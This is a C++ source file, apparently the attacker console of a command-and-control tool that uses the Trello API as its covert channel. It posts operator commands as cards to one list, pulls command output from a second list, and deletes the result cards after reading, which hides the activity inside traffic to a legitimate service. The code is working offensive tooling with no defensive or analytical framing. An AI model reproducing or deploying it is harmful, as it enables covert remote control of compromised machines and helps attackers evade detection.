// attacker.cpp
// Compile: cl /EHsc attacker.cpp /link winhttp.lib
#include "http_utils.h"
#include <iostream>
#include <thread>
#include <chrono>

const std::string API_KEY  = "YOUR_API_KEY";
const std::string TOKEN    = "YOUR_TOKEN";
const std::string COMMANDS_LIST_ID = "YOUR_COMMANDS_LIST_ID";
const std::string RESULTS_LIST_ID  = "YOUR_RESULTS_LIST_ID";

std::wstring BuildPath(const std::string& endpoint) {
    std::string full = endpoint + "?key=" + API_KEY + "&token=" + TOKEN;
    return std::wstring(full.begin(), full.end());
}

void PostCommand(const std::string& command) {
    std::string fullQuery = "?key=" + API_KEY + "&token=" + TOKEN +
                            "&idList=" + COMMANDS_LIST_ID +
                            "&name=" + command;
    std::wstring wPath = std::wstring(L"/1/cards") + std::wstring(fullQuery.begin(), fullQuery.end());
    HttpPost(L"api.trello.com", wPath.c_str(), "");
    std::cout << "[+] Command posted.\n";
}

void FetchResults() {
    std::string listPath = "/1/lists/" + RESULTS_LIST_ID + "/cards?filter=open";
    std::wstring wListPath = BuildPath(listPath);
    std::string cardsJson = HttpGet(L"api.trello.com", wListPath.c_str());
    if (cardsJson.empty()) {
        std::cout << "No results or network error.\n";
        return;
    }
    std::vector<std::string> cardIds   = JsonExtractArrayStrings(cardsJson, "id");
    std::vector<std::string> cardNames = JsonExtractArrayStrings(cardsJson, "name");
    std::vector<std::string> cardDescs = JsonExtractArrayStrings(cardsJson, "desc");

    for (size_t i = 0; i < cardIds.size(); ++i) {
        std::cout << "\n===== Result =====\n";
        std::cout << "Command: " << cardNames[i] << "\n";
        std::cout << cardDescs[i] << "\n";
        // Delete the result card after reading
        std::string deletePath = "/1/cards/" + cardIds[i];
        std::wstring wDeletePath = BuildPath(deletePath);
        HttpDelete(L"api.trello.com", wDeletePath.c_str());
    }
    if (cardIds.empty()) {
        std::cout << "No new results.\n";
    }
}

int main() {
    std::cout << "Trello C2 Attacker Console\n";
    std::cout << "Commands: 'cmd <command>' to execute, 'results' to fetch output, 'quit' to exit\n";
    std::string input;
    while (true) {
        std::cout << ">> ";
        std::getline(std::cin, input);
        if (input == "quit") break;
        if (input.rfind("cmd ", 0) == 0) {
            std::string command = input.substr(4);
            PostCommand(command);
        } else if (input == "results") {
            FetchResults();
        } else {
            std::cout << "Unknown command.\n";
        }
    }
    return 0;
}